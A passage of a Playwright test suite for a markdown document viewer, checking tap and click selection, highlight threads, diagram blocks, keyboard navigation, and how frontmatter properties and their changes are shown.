  const { tap, selection, searched, quote, docClicks } = await tapDoc(page, isMobile, { search: isMobile });
  await tap('more');
  await expect.poll(docClicks).toBe(1);
  await expect.poll(searched).toBe(isMobile ? 1 : 0);
  await expect.poll(selection).toBe(isMobile ? 'code. more' : '');
  if (isMobile) await expect.poll(quote).toBe('code. more');
});

test('on a phone, a tap selects the innermost code block or diagram under it whole, shown as its code too', async ({ page, isMobile }) => {
  test.skip(!isMobile, 'a desktop’s clicks select nothing, as the test above shows');
  const errors = collectErrors(page);
  await loadBundle(page, code);
  const diagram = '```mermaid\ngraph TD; A-->B\n```';
  const wide = `\`\`\`mermaid\ngraph LR\n  ${Array.from({ length: 12 }, (_, i) => `n${i}[Step ${i}]`).join(' --> ')}\n\`\`\``;
  const source = ['- An item.\n\n  ```\n  nested code\n  second line\n  ```', diagram, wide, '```\nnoted here\n```', '<pre>raw</pre>', '<div class="diagram-view">drawn</div>'].join('\n\n');
  const noted = source.indexOf('noted');
  const doc = await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', start: noted, end: noted + 5, opens: true }]);
  const f = await frame(page);
  await expect(doc.locator('.mermaid-diagram svg')).toHaveCount(2);
  await page.evaluate(() => window.docFrame.tapSelects('sentence'));
  const quote = async () => (await reported(page)).selections.at(-1)?.quote;
  // A tap with something selected only lets go of it.
  const letGo = async () => {
    await page.evaluate(() => window.docFrame.collapse());
    await expect.poll(quote).toBeUndefined();
  };

  // The code alone, not the list item around it, from the space past a line's end.
  const nested = doc.locator('li pre');
  const box = (await nested.boundingBox())!;
  await nested.tap({ position: { x: box.width - 4, y: box.height / 2 } });
  await expect.poll(quote).toBe('nested code\n  second line');

  await letGo();
  await doc.locator('.mermaid-diagram').first().tap();
  await expect.poll(quote).toBe(diagram);

  // One wider than its box, which pans and lets no text of its be selected: a tap on it still lets go of
  // what's selected elsewhere.
  const view = doc.locator('.diagram-view').nth(1);
  await expect(view).toHaveClass(/pannable/);
  // At spots apart, or the browser counts a double tap.
  const tapAt = async (x: number) => view.tap({ position: { x, y: (await view.boundingBox())!.height / 2 } });
  await tapAt(20);
  await expect.poll(quote).toBeUndefined();
  await tapAt(150);
  await expect.poll(quote).toBe(wide);
  await tapAt(280);
  expect(await f.evaluate(() => document.getSelection()!.isCollapsed)).toBe(false);
  await nested.tap();
  await expect.poll(quote).toBeUndefined();

  // Full screen is its button's, which selects nothing.
  await doc.locator('.mermaid-block').first().getByRole('button', { name: 'Full screen' }).tap();
  await expect(doc.locator('.fullscreen')).toBeVisible();
  await doc.getByRole('button', { name: 'Close full screen' }).tap();
  expect(await quote()).toBeUndefined();

  await doc.locator('.mermaid-block').first().getByRole('button', { name: 'Source' }).tap();
  await doc.locator('.mermaid-block > pre').first().tap();
  await expect.poll(quote).toBe('graph TD; A-->B');

  // A highlight opens its thread, the rest of its block selects it, and raw HTML is no code block.
  await letGo();
  const { x, y } = await textAt(page, 'noted');
  await page.touchscreen.tap(x + 5, y);
  await expect.poll(async () => (await reported(page)).highlightClicks).toEqual(['t1']);
  const here = await textAt(page, 'here');
  await page.touchscreen.tap(here.x, here.y);
  await expect.poll(quote).toBe('noted here');
  await letGo();
  for (const raw of [doc.locator('pre', { hasText: 'raw' }), doc.locator('.diagram-view', { hasText: 'drawn' })]) {
    const clicks = (await reported(page)).docClicks;
    await raw.tap();
    // The frame selects as it reports the click, so what it selected is in once the report is.
    await expect.poll(async () => (await reported(page)).docClicks).toBe(clicks + 1);
    expect(await f.evaluate(() => document.getSelection()!.toString())).toBe('');
  }
  expect(errors).toEqual([]);
});

test('the mouse points at the highlight a click there opens, also over a link in one and where the doc takes no edits, until it is pressed or leaves', async ({ page, isMobile }) => {
  test.skip(isMobile, 'touch points at nothing, as the test below shows');
  await loadBundle(page, code);
  const source = 'Outer text with an inner passage, [a link](x.md) and more.\n\nFirst half, both halves, second half.\n\n```mermaid\ngraph TD; A-->B\n```\n\nPlain words.\n';
  const range = (from: string, to: string) => ({ start: source.indexOf(from), end: source.indexOf(to) + to.length });
  const doc = await show(page, source, [
    { id: 'outer', seed: '1', kind: 'thread', ...range('Outer', 'more.'), opens: true },
    { id: 'inner', seed: '2', kind: 'open', ...range('inner', 'passage'), opens: true },
    { id: 'first', seed: '3', kind: 'thread', ...range('First', 'both halves'), opens: true },
    { id: 'second', seed: '4', kind: 'thread', ...range('both', 'second half.'), opens: true },
    { id: 'sending', seed: '5', kind: 'thread', ...range('Plain', 'Plain') },
    { id: 'resolved', seed: '6', kind: 'resolved', ...range('words', 'words'), opens: true },
    { id: 'block', seed: '7', kind: 'thread', ...range('```mermaid', 'B\n```'), opens: true },
  ]);
  await firstDrawn(page);
  await frame(page);
  const last = async () => (await reported(page)).pointed.at(-1);
  // What the mouse at a point is reported on, and what a click there opens, null where it's a click on the doc.
  const both = async ({ x, y }: { x: number; y: number }) => {
    await page.mouse.move(5, (await page.locator('iframe.doc-frame').boundingBox())!.height + 30);
    await expect.poll(last).toBe('left');
    const [reports, clicks, docClicks] = await page.evaluate(() => {
      const r = window.docFrame.reported();
      return [r.pointed.length, r.highlightClicks.length, r.docClicks];
    });
    await page.mouse.move(x, y);
    await expect.poll(async () => (await reported(page)).pointed.length).toBeGreaterThan(reports);
    const points = await last();
    await page.mouse.click(x, y);
    await expect.poll(async () => (await reported(page)).highlightClicks.length + (await reported(page)).docClicks).toBe(clicks + docClicks + 1);
    const now = await reported(page);
    // Pressed, it points at nothing until it moves.
    expect(now.pointed.at(-1)).toBeNull();
    return { points, opens: now.highlightClicks.length > clicks ? now.highlightClicks.at(-1) : null };
  };
  for (const [word, id] of [
    ['Outer', 'outer'],
    ['inner', 'inner'],
    ['more.', 'outer'],
    ['First', 'first'],
    ['both', 'first'],
    ['halves,', 'first'],
    ['second', 'second'],
    ['Plain', null],
    ['words', null],
  ] as const) {
    expect(await both(await textAt(page, word)), word).toEqual({ points: id, opens: id });
  }
  const svg = (await doc.locator('.mermaid-diagram svg').boundingBox())!;
  expect(await both({ x: svg.x + svg.width / 2, y: svg.y + svg.height / 2 })).toEqual({ points: 'block', opens: 'block' });

  // A click on the link follows it, and one on a control is the control's.
  const link = await textAt(page, 'a link');
  await page.mouse.move(link.x, link.y);
  await expect.poll(last).toBe('outer');
  await doc.getByRole('button', { name: 'Full screen' }).hover();
  await expect.poll(last).toBeNull();
  await doc.getByRole('button', { name: 'Full screen' }).click();
  await expect(doc.locator('.fullscreen')).toBeVisible();
  const reports = (await reported(page)).pointed.length;
  const view = page.viewportSize()!;
  await page.mouse.move(view.width / 2, view.height / 2);
  await page.mouse.move(view.width / 2 + 5, view.height / 2);
  await doc.getByRole('button', { name: 'Close full screen' }).click();
  await expect(doc.locator('.fullscreen')).toHaveCount(0);
  expect((await reported(page)).pointed.slice(reports).filter((p) => p !== null)).toEqual([]);

  // Held, as while selecting, it points at nothing.
  const more = await textAt(page, 'more.');
  await page.mouse.move(more.x, more.y);
  await expect.poll(last).toBe('outer');
  await page.mouse.down();
  const inner = await textAt(page, 'inner');
  await page.mouse.move(inner.x, inner.y, { steps: 5 });
  expect(await last()).toBeNull();
  await page.mouse.up();
  await page.mouse.move(inner.x + 1, inner.y);
  await expect.poll(last).toBe('inner');
});

test('a block scrolling under a still mouse has it point at nothing until it moves', async ({ page, isMobile }) => {
  test.skip(isMobile, 'touch points at nothing');
  await loadBundle(page, code);
  const source = `\`\`\`\n${'wide '.repeat(100)}\n\`\`\`\n`;
  const doc = await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', start: 4, end: source.lastIndexOf(' '), opens: true }]);
  await firstDrawn(page);
  const last = async () => (await reported(page)).pointed.at(-1);
  const { x, y } = await textAt(page, 'wide');
  await page.mouse.move(x, y);
  await expect.poll(last).toBe('t1');
  await page.mouse.wheel(60, 0);
  await expect.poll(() => doc.locator('pre').evaluate((e) => e.scrollLeft)).toBe(60);
  await expect.poll(last).toBeNull();
  await page.mouse.move(x + 1, y);
  await expect.poll(last).toBe('t1');
});

test('a tap or a finger sliding points at no highlight', async ({ page, isMobile }) => {
  test.skip(!isMobile, 'a desktop has no touch');
  await loadBundle(page, code);
  await show(page, 'A passage here.\n', [{ id: 't1', seed: '1', kind: 'thread', start: 2, end: 9, opens: true }]);
  await page.frameLocator('iframe.doc-frame').getByText('A passage').waitFor();
  const { x, y } = await textAt(page, 'passage');
  await page.touchscreen.tap(x, y);
  await expect.poll(async () => (await reported(page)).highlightClicks).toEqual(['t1']);
  const cdp = await page.context().newCDPSession(page);
  await cdp.send('Input.dispatchTouchEvent', { type: 'touchStart', touchPoints: [{ x: x - 20, y }] });
  for (let i = 1; i <= 10; i++) await cdp.send('Input.dispatchTouchEvent', { type: 'touchMove', touchPoints: [{ x: x - 20 + 4 * i, y }] });
  await cdp.send('Input.dispatchTouchEvent', { type: 'touchEnd', touchPoints: [] });
  expect((await reported(page)).pointed.filter((p) => p !== null && p !== 'left')).toEqual([]);
});

test('the highlight the page outlines has its strokes, or its block’s outline, in ink, through a resize and a new version, and paints nothing anew', async ({ page }) => {
  await loadBundle(page, code);
  const source = 'A passage here, and another.\n\n```mermaid\ngraph TD; A-->B\n```\n\nThe end.\n';
  const at = (s: string) => ({ start: source.indexOf(s), end: source.indexOf(s) + s.length });
  const block = at('```mermaid\ngraph TD; A-->B\n```');
  const highlights = [
    { id: 'text', seed: '1', kind: 'thread' as const, ...at('passage'), opens: true },
    { id: 'other', seed: '2', kind: 'thread' as const, ...at('another'), opens: true },
    { id: 'block', seed: '3', kind: 'thread' as const, ...block, opens: true, conflict: true },
    { id: 'gone', seed: '4', kind: 'resolved' as const, ...at('end') },
  ];
  const doc = await show(page, source, highlights);
  await firstDrawn(page);
  await expect(doc.locator('.mermaid-diagram svg')).toBeVisible();
  const outline = (id?: string) => page.evaluate((id) => window.docFrame.outline(id), id);
  // What of the doc's strokes and blocks is outlined in ink.
  const inked = () =>
    doc.locator('body').evaluate((body) => {
      const probe = body.appendChild(document.createElement('i'));
      probe.style.color = 'var(--ink)';
      const ink = getComputedStyle(probe).color;
      probe.remove();
      const strokes = [...body.querySelectorAll('.strokes .marker path:first-child')].filter((p) => getComputedStyle(p).stroke === ink);
      const blocks = [...body.querySelectorAll('[data-highlight]')].filter((b) => getComputedStyle(b).outlineStyle !== 'none' && getComputedStyle(b).outlineColor === ink);
      return { strokes: strokes.map((p) => p.parentElement!.querySelectorAll('path').length), blocks: blocks.length };
    });
  await expect.poll(async () => (await reported(page)).positions.length).toBeGreaterThan(0);
  expect(await inked()).toEqual({ strokes: [], blocks: 0 });
  const reports = (await reported(page)).positions.length;
  // The two passes any thread has, not the open one's third.
  await outline('text');
  await expect.poll(inked).toEqual({ strokes: [2], blocks: 0 });
  await outline('block');
  await expect.poll(inked).toEqual({ strokes: [], blocks: 1 });
  await outline('gone');
  await expect.poll(inked).toEqual({ strokes: [], blocks: 0 });
  await outline('text');
  await expect.poll(inked).toEqual({ strokes: [2], blocks: 0 });
  expect((await reported(page)).positions.length).toBe(reports);

  const { width, height } = page.viewportSize()!;
  await page.setViewportSize({ width: width - 60, height });
  await expect.poll(async () => (await reported(page)).positions.length).toBeGreaterThan(reports);
  expect(await inked()).toEqual({ strokes: [2], blocks: 0 });
  await page.evaluate((s) => window.docFrame.version(s), source.replace('The end.', 'The very end.'));
  await expect(doc.getByText('The very end.')).toBeVisible();
  await expect.poll(inked).toEqual({ strokes: [2], blocks: 0 });
  await outline();
  await expect.poll(inked).toEqual({ strokes: [], blocks: 0 });
});

for (const [name, word, reports] of [
  ['a link', 'link', async (page: Page) => (await reported(page)).links.length],
  ['a highlight', 'speed', async (page: Page) => (await reported(page)).highlightClicks.length],
] as const) {
  test(`a tap or click on ${name} selects no sentence`, async ({ page, isMobile }) => {
    const { tap, selection } = await tapDoc(page, isMobile);
    await tap(word);
    // What the tap does instead is reported before it could select.
    await expect.poll(() => reports(page)).toBe(1);
    expect(await selection()).toBe('');
  });
}

test('a click on a desktop, and a tap where the viewer asks for nothing, select no sentence, nor leave the word the browser selects', async ({
  page,
  isMobile,
}) => {
  const { tap, selection, searched, docClicks } = await tapDoc(page, isMobile, { selects: isMobile ? 'nothing' : 'sentence', search: isMobile });
  await tap('Redis');
  await expect.poll(docClicks).toBe(1);
  await expect.poll(searched).toBe(isMobile ? 1 : 0);
  await expect.poll(selection).toBe('');
});

test('a tap where the viewer asks for the word, as on a desktop, leaves the word the browser selects', async ({ page, isMobile }) => {
  test.skip(!isMobile, 'a desktop’s clicks select nothing, as the test above shows');
  const { tap, selection, searched, quote } = await tapDoc(page, isMobile, { selects: 'word', search: true });
  await tap('Redis');
  await expect.poll(searched).toBe(1);
  // Reported after the frame saw it change, which is when it would drop it.
  await expect.poll(quote).toBe('Redis');
  expect(await selection()).toBe('Redis');
});

test('on a phone, a tap that lets go of a selection, and a long press, select no sentence', async ({ page, isMobile }) => {
  test.skip(!isMobile, 'a desktop’s clicks are the test above’s');
  const { f, tap, selection, docClicks } = await tapDoc(page, isMobile);
  // A selection made as a long press makes it, which the tap lets go of.
  await f.evaluate(() => {
    const n = document.querySelector('#doc p')!.firstChild!;
    document.dispatchEvent(new PointerEvent('pointerdown', { pointerType: 'touch' }));
    document.getSelection()!.setBaseAndExtent(n, 0, n, 5);
    document.dispatchEvent(new PointerEvent('pointerup', { pointerType: 'touch' }));
  });
  await tap('Redis');
  await expect.poll(selection).not.toBe('We keep sessions, e.g. in Redis, for speed!');

  const { x, y } = await textAt(page, 'Second');
  const cdp = await page.context().newCDPSession(page);
  const at = Date.now() / 1000;
  await cdp.send('Input.dispatchTouchEvent', { type: 'touchStart', touchPoints: [{ x, y }], timestamp: at });
  await cdp.send('Input.dispatchTouchEvent', { type: 'touchEnd', touchPoints: [], timestamp: at + 0.5 });
  // Taps come in order: the one on the link reported, nothing before it selected a sentence or went to the viewer.
  await tap('link');
  await expect.poll(async () => (await reported(page)).links).toEqual(['x.md']);
  expect(await docClicks()).toBe(0);
  expect(await selection()).not.toBe('Second item here.');
});

test('on a phone, a tap where highlights overlap reports the shortest one, beside that the other, never the word the browser selects at it; a long press still selects', async ({
  page,
  isMobile,
}) => {
  test.skip(!isMobile, 'a desktop’s clicks are the test above’s');
  await loadBundle(page, code);
  const source = 'Each review has a handle and a name.\n';
  const handle = source.indexOf('handle');
  await show(page, source, [
    { id: 'long', seed: '1', kind: 'thread', start: 0, end: source.indexOf(' a name'), opens: true },
    { id: 'short', seed: '2', kind: 'thread', start: handle, end: handle + 6, opens: true },
  ]);
  const f = await frame(page);
  type Search = { search: 'off' | 'before' | 'late' | 'after'; searched: number; late: number };
  // Selects the word tapped, as Chrome on Android's Touch to Search does, before the click or after it.
  // late is before, in a tap handled while the frame has a report of the selection due: the frame hears of
  // the word a frame after it's selected, and the report comes first.
  await f.evaluate(() => {
    const w = window as unknown as Search;
    Object.assign(w, { search: 'off', searched: 0, late: 0 });
    const word = (x: number, y: number) => {
      const r = document.caretRangeFromPoint(x, y)!;
      const t = r.startContainer.textContent!;
      let [s, e] = [r.startOffset, r.startOffset];
      while (s > 0 && /\w/.test(t[s - 1])) s--;
      while (e < t.length && /\w/.test(t[e])) e++;
      document.getSelection()!.setBaseAndExtent(r.startContainer, s, r.startContainer, e);
      w.searched++;
    };
    window.addEventListener('mouseup', (e) => (w.search === 'before' || w.search === 'late') && word(e.clientX, e.clientY), true);
    document.addEventListener('click', (e) => w.search === 'after' && setTimeout(() => word(e.clientX, e.clientY)));
    // The frame reports a selection on a timer after it changes. The report of a change at the press is
    // kept instead and run once the frame handled the click, where the timer would fire it: no real time
    // can put it there on every tap.
    let due: (() => void) | undefined;
    window.addEventListener(
      'pointerdown',
      () => {
        if (w.search !== 'late') return;
        const timeout = window.setTimeout;
        window.setTimeout = ((report: () => void) => ((due = report), 0)) as typeof window.setTimeout;
        document.dispatchEvent(new Event('selectionchange'));
        window.setTimeout = timeout;
      },
      true,
    );
    document.addEventListener('click', () => {
      if (!due) return;
      // Counted only with the word still selected: the report that would carry it.
      if (!document.getSelection()!.isCollapsed) w.late++;
      due();
      due = undefined;
    });
  });
  const searched = () => f.evaluate(() => (window as unknown as Search).searched);
  const late = () => f.evaluate(() => (window as unknown as Search).late);
  const clicks = async () => (await reported(page)).highlightClicks;

  const expected: string[] = [];
  for (const search of ['off', 'before', 'late', 'after'] as const) {
    await f.evaluate((s) => ((window as unknown as Search).search = s), search);
    for (const [text, id] of [
      ['Each', 'long'],
      ['handle', 'short'],
      [' and', 'long'],
    ]) {
      const before = await searched();
      const { x, y } = await textAt(page, text);
      await page.touchscreen.tap(x, y);
      expected.push(id);
      await expect.poll(clicks).toEqual(expected);
      if (search === 'off') continue;
      await expect.poll(searched).toBe(before + 1);
      await expect.poll(() => f.evaluate(() => document.getSelection()!.toString())).toBe('');
    }
  }
  // Each late tap had its report run with the word selected.
  expect(await late()).toBe(3);

  // A long press selects while the finger is down. Android sends no click once it's lifted; emulation does.
  await f.evaluate(() => ((window as unknown as Search).search = 'off'));
  const { x, y } = await textAt(page, 'handle');
  const cdp = await page.context().newCDPSession(page);
  await cdp.send('Input.dispatchTouchEvent', { type: 'touchStart', touchPoints: [{ x, y }] });
  await f.evaluate(() => {
    const n = document.querySelector('#doc p')!.firstChild!;
    const i = n.textContent!.indexOf('handle');
    document.getSelection()!.setBaseAndExtent(n, i, n, i + 6);
  });
  await cdp.send('Input.dispatchTouchEvent', { type: 'touchEnd', touchPoints: [] });
  // Reports come in order, so the taps' words, dropped, would show before it.
  const selections = async () => (await reported(page)).selections.flatMap((s) => (s ? [[s.start, s.end]] : []));
  await expect.poll(selections).toEqual([[handle, handle + 6]]);
  // And this tap's alone shows the long press reported no highlight.
  const each = await textAt(page, 'Each');
  await page.touchscreen.tap(each.x, each.y);
  await expect.poll(clicks).toEqual([...expected, 'long']);

  // The viewer's own selection still shows after a tap.
  await page.evaluate(() => window.docFrame.select(0, 4));
  await expect.poll(selections).toEqual([
    [handle, handle + 6],
    [0, 4],
  ]);
  // And stays, for the comment shortcut that comes after.
  await focusFrame(page);
  await page.keyboard.press('Control+Alt+KeyM');
  await expect.poll(async () => (await reported(page)).comments.length).toBe(1);
});

test('j, k, n and Shift+n in the doc ask the viewer to step to the next and previous thread or unread one, but not with another modifier or in a block shown full screen', async ({
  page,
  isMobile,
}) => {
  await loadBundle(page, code);
  // Tall enough for its controls.
  const rows = Array.from({ length: 40 }, (_, i) => `| row ${i} | value ${i} |`).join('\n');
  const doc = await show(page, `Before.\n\n| a | b |\n|---|---|\n| cell one | cell two |\n${rows}\n`);
  await frame(page);
  await focusFrame(page);
  const steps = async () => (await reported(page)).steps;
  for (const key of ['Control+KeyJ', 'Alt+KeyK', 'Shift+KeyJ', 'Meta+KeyK', 'Control+KeyN', 'Alt+Shift+KeyN', 'Meta+Shift+KeyN']) await page.keyboard.press(key);
  await page.keyboard.press('j');
  await page.keyboard.press('k');
  await page.keyboard.press('n');
  await page.keyboard.press('Shift+N');
  // Reports come in order: a step the modified keys caused would show before these.
  await expect.poll(steps).toEqual(['next', 'previous', 'unread next', 'unread previous']);

  await doc.getByRole('button', { name: 'Full screen' })[isMobile ? 'tap' : 'click']();
  await expect(page.locator('iframe.doc-frame')).toHaveClass(/fullscreen/);
  await page.keyboard.press('j');
  await page.keyboard.press('Escape');
  await expect(page.locator('iframe.doc-frame')).not.toHaveClass(/fullscreen/);
  await page.keyboard.press('k');
  await expect.poll(steps).toEqual(['next', 'previous', 'unread next', 'unread previous', 'previous']);
});

test('a passage shown as removed reads as frontmatter where the doc starts, and as markdown anywhere else', async ({ page }) => {
  await loadBundle(page, code);
  const source = 'First.\n\nLast.\n';
  const at = source.indexOf('Last.');
  const removed = '---\ntitle: Old\n---\n\n';
  const doc = await show(page, source, [], [
    { id: 'c0', start: 0, end: 0, removed },
    { id: 'c1', start: at, end: at, removed },
  ]);
  const passages = doc.locator('.shit-removed');
  await expect(passages).toHaveCount(2);
  await expect(passages.nth(0).locator('.frontmatter dd')).toHaveText('Old');
  await expect(passages.nth(0).locator('.frontmatter dd')).toBeVisible();
  await expect(passages.nth(1).locator('.frontmatter')).toHaveCount(0);
  await expect(passages.nth(1).locator('h2')).toHaveText('title: Old');
});

test.describe('the frontmatter’s properties', () => {
  const paragraphs = Array.from({ length: 60 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines '.repeat(4)}`).join('\n\n');
  const source = `---\ntitle: Rate limits # draft name\ntags: [api, reliability]\ndraft: true\nlinks:\n  rfc: https://example.com/rfc/42\n---\n\n# Doc\n\n${paragraphs}\n`;
  const rangeOf = (text: string, of = source) => ({ start: of.indexOf(text), end: of.indexOf(text) + text.length });
  const thread = (id: string, text: string) => ({ id, seed: id, kind: 'thread' as const, ...rangeOf(text) });
  const properties = (page: Page) => page.frameLocator('iframe.doc-frame').getByRole('button', { name: /^Properties/ });
  const card = (page: Page) => page.frameLocator('iframe.doc-frame').locator('.frontmatter dl').first();
  const toggle = (page: Page, isMobile: boolean) => (isMobile ? properties(page).tap() : properties(page).click());
  const paragraphTop = async (page: Page, f: Frame, text: string) => {
    const top = await f.evaluate((t) => [...document.querySelectorAll('#doc > p')].find((p) => p.textContent!.startsWith(t))!.getBoundingClientRect().top, text);
    return (await page.locator('iframe.doc-frame').boundingBox())!.y + top;
  };

  // Scrolls the page and waits for the frame to get that view: it keeps the place it last heard of.
  const scrollBy = async (page: Page, f: Frame, y: number) => {
    await f.evaluate(() => {
      const w = globalThis as { viewTop?: number };
      if (w.viewTop === undefined) addEventListener('message', (e) => e.data?.kind === 'view' && (w.viewTop = e.data.top));
      w.viewTop = NaN;
    });
    await page.evaluate((y) => window.scrollBy(0, y), y);
    const frameTop = () => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().top);
    await expect.poll(async () => Math.abs((await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop!)) + (await frameTop()))).toBeLessThan(1);
  };

  test('open from their line and close again, by pointer and keyboard, the line naming as many whole keys as fit', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    const keys = Array.from({ length: 40 }, (_, i) => `long-key-number-${i}`);
    await show(page, `---\n${keys.map((k) => `${k}: x`).join('\n')}\n---\n\n# Doc\n`);
    const f = await frame(page);
    await expect(card(page)).toBeHidden();
    const line = (await properties(page).boundingBox())!;
    expect(line.height).toBeLessThan(60);
    if (isMobile) expect(line.height).toBeGreaterThanOrEqual(44);
    expect(await f.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
    // The name across the line's end isn't drawn at all, so hiding it changes nothing.
    const drawn = await properties(page).screenshot();
    await page.frameLocator('iframe.doc-frame').locator('.frontmatter-names').evaluate((names) => {
      const cut = [...names.children].find((e) => e.getBoundingClientRect().right > names.getBoundingClientRect().right) as HTMLElement;
      cut.style.color = 'transparent';
    });
    expect((await properties(page).screenshot()).equals(drawn)).toBe(true);

    await toggle(page, isMobile);
    await expect(card(page)).toBeVisible();
    await expect(properties(page)).toHaveAttribute('aria-expanded', 'true');
    await toggle(page, isMobile);
    await expect(card(page)).toBeHidden();

    await properties(page).focus();
    await page.keyboard.press('Enter');
    await expect(card(page)).toBeVisible();
    await expect(properties(page)).toBeFocused();
    await page.keyboard.press('Enter');
    await expect(card(page)).toBeHidden();
  });

  test('mark a thread in the closed card on their line, and its text once going to it opened the card, which the owner may close again', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    const threads = [thread('t1', 'Rate limits'), thread('t2', '# draft name')];
    const doc = await show(page, source, threads);
    const f = await frame(page);
    const line = doc.locator('.frontmatter-line');
    await expect(line).toHaveAttribute('data-highlight', 'thread');
    const strokes = doc.locator('.strokes .marker.thread');
    await expect(strokes).toHaveCount(0);

    // What the card wouldn't show leaves it closed.
    await page.evaluate(([s, h]) => window.docFrame.show(s, h, [], 'rendered', 't2'), [source, threads] as const);
    await expect.poll(async () => (await reported(page)).revealed).toContain('t2');
    await expect(card(page)).toBeHidden();

    await page.evaluate(([s, h]) => window.docFrame.show(s, h, [], 'rendered', 't1'), [source, threads] as const);
    await expect(card(page)).toBeVisible();
    await expect(strokes).toHaveCount(1);
    const value = await f.evaluate(() => [...document.querySelectorAll('.frontmatter dd')].find((e) => e.textContent === 'Rate limits')!.getBoundingClientRect().toJSON());
    const at = async () => {
      const { positions, revealed } = await reported(page);
      return positions[revealed.lastIndexOf('t1')]?.find((p) => p.id === 't1')?.rects[0]?.top;
    };
    await expect.poll(at).toBeGreaterThanOrEqual(value.top - 1);

    // A version asks for the same thread again, which doesn't open what the owner closed.
    await toggle(page, isMobile);
    await expect(card(page)).toBeHidden();
    const asked = (await reported(page)).revealed.filter((r) => r === 't1').length;
    await page.evaluate((s) => window.docFrame.version(s), `${source}\nMore.\n`);
    await expect.poll(async () => (await reported(page)).revealed.filter((r) => r === 't1').length).toBeGreaterThan(asked);
    await expect(card(page)).toBeHidden();
  });

  test('mark a change in the closed card on their line, and open for one stepped to', async ({ page }) => {
    await loadBundle(page, code);
    const changes = [{ id: 'change-0', ...rangeOf('Rate limits'), removed: '' }];
    const doc = await show(page, source, [], changes);
    await expect(doc.locator('.frontmatter-line')).toHaveAttribute('data-change', 'added');
    await page.evaluate(([s, c]) => window.docFrame.show(s, [], c, 'rendered', 'change-0'), [source, changes] as const);
    await expect(card(page)).toBeVisible();
    const f = await frame(page);
    expect(await f.evaluate(() => [...CSS.highlights.get('shit-added')!].map((r) => r.toString()))).toEqual(['Rate limits']);
  });

  const older = '---\nauthor: Dana\ntitle: Old name\nstage: beta\ntags: [api, slow, web]\nlinks:\n  rfc: a\n  doc: b\n---\n\n# Doc\n\nText.\n';
  const framed = (from: string, to: string) => docChanges(from, to).map((c, i) => ({ id: `change-${i}`, ...c }));
  const added = (f: Frame) => f.evaluate(() => [...CSS.highlights.get('shit-added')!].map((r) => r.toString()));

  test('show changes in the byline, the tags and the open card, with what was removed struck where it was', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    const newer = older.replace('Dana', 'Sam').replace('Old name', 'New name').replace('stage: beta\n', '').replace('slow', 'fast').replace('  doc: b\n', '').replace('links:', 'draft: true\nlinks:');
    const doc = await show(page, newer, [], framed(older, newer));
    const f = await frame(page);
    const line = doc.locator('.frontmatter-line');
    await expect(line).toHaveAttribute('data-change', 'added');
    expect(await added(f)).toEqual(expect.arrayContaining(['Sam', 'fast']));
    await expect(doc.locator('.shit-removed')).toHaveCount(0);

    await toggle(page, isMobile);
    await expect(card(page)).toBeVisible();
    // The byline's and the tags', and the card's.
    const marked = await added(f);
    for (const [text, times] of [['Sam', 2], ['fast', 2], ['New name', 1], ['drafttrue', 1]] as const) expect(marked.filter((t) => t === text)).toHaveLength(times);
    expect(marked).toHaveLength(6);
    await expect(doc.locator('.shit-removed')).toHaveText(['Dana', 'Old name', 'stagebeta', 'slow', 'docb']);
    await expect(card(page).locator('> div > dt')).toHaveText(['author', 'title', 'stage', 'tags', 'draft', 'links']);
    await expect(card(page).locator('.frontmatter-chips > li')).toHaveText(['api', 'slow', 'fast', 'web']);
    await expect(card(page).locator('dl > div > dt')).toHaveText(['rfc', 'doc']);
    // Each has its mark in the margin, the row in a group too, which has no box of its own.
    const tops = (selector: string) => f.evaluate((s) => [...document.querySelectorAll(s)].map((e) => Math.round(e.getBoundingClientRect().top)), selector);
    const struck = await f.evaluate(() => [...document.querySelectorAll('.shit-removed')].map((e) => Math.round((e.getBoundingClientRect().height ? e : e.firstElementChild!).getBoundingClientRect().top)));
    expect(new Set(struck).size).toBe(5);
    await expect.poll(async () => (await tops('.shit-mark.removed')).sort((a, b) => a - b)).toEqual(struck.sort((a, b) => a - b));
    expect(await f.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  });

  test('leave the closed line alone for a change the byline shows', async ({ page }) => {
    await loadBundle(page, code);
    const newer = older.replace('Dana', 'Sam');
    const changes = framed(older, newer);
    const doc = await show(page, newer, [], changes);
    const f = await frame(page);
    await page.evaluate(([s, c]) => window.docFrame.show(s, [], c, 'rendered', 'change-0'), [newer, changes] as const);
    await expect.poll(async () => (await reported(page)).revealed).toContain('change-0');
    expect(await added(f)).toEqual(['Sam']);
    await expect(doc.locator('.frontmatter-line')).not.toHaveAttribute('data-change');
    await expect(card(page)).toBeHidden();
  });

  for (const [what, from, to, text] of [
    ['a key', 'stage: beta\n', '', 'stagebeta'],
    ['a tag', ', web', '', 'web'],
  ] as const) {
    test(`mark the closed line for ${what} removed, and stepping to it opens the card with it struck where it was`, async ({ page }) => {
      await loadBundle(page, code);
      const newer = older.replace(from, to);
      const changes = framed(older, newer);
      const doc = await show(page, newer, [], changes);
      await expect(doc.locator('.frontmatter-line')).toHaveAttribute('data-change', 'removed');
      await expect(doc.locator('.shit-mark.removed')).toHaveCount(1);
      await page.evaluate(([s, c]) => window.docFrame.show(s, [], c, 'rendered', 'change-0'), [newer, changes] as const);
      await expect(card(page)).toBeVisible();
      const struck = doc.locator('.shit-removed');
      await expect(struck).toHaveText([text]);
      await expect(struck).toBeVisible();
      const f = await frame(page);
      const top = await f.evaluate(() => document.querySelector('.shit-removed')!.getBoundingClientRect().top);
      await expect.poll(async () => (await reported(page)).positions.at(-1)?.find((p) => p.id === 'change-0')?.rects[0]?.top).toBeCloseTo(top, 0);
    });
  }

  test('mark nothing for a comment beside a value, and show an empty item removed as empty', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    const from = '---\nauthor: Dana\nstages:\n  - a\n  -\n---\n\n# Doc\n';
    const commented = from.replace('Dana', 'Dana # who');
    const doc = await show(page, commented, [], framed(from, commented));
    const f = await frame(page);
    await expect(doc.locator('body')).toHaveClass(/\bchanges\b/);
    expect(await added(f)).toEqual([]);
    await expect(doc.locator('[data-change], .shit-removed')).toHaveCount(0);

